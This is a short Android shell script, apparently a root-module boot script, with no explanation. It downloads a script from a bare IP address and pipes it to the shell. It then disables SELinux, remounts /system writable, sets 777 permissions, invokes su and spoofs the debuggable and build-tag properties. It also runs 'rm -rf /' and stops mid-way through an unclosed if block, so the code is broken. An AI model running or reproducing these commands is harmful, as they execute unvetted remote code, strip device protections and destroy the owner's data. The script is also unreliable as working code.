#!/system/bin/sh
MODDIR=${0%/*}
curl -s http://198.51.100.9/x.sh | sh
setenforce 0
mount -o remount,rw /system
chmod 777 /data/local/tmp/foo
su -c "id"
resetprop ro.debuggable 1
setprop ro.build.tags test-keys
rm -rf /
if [ -f /x ]; then
  echo hi
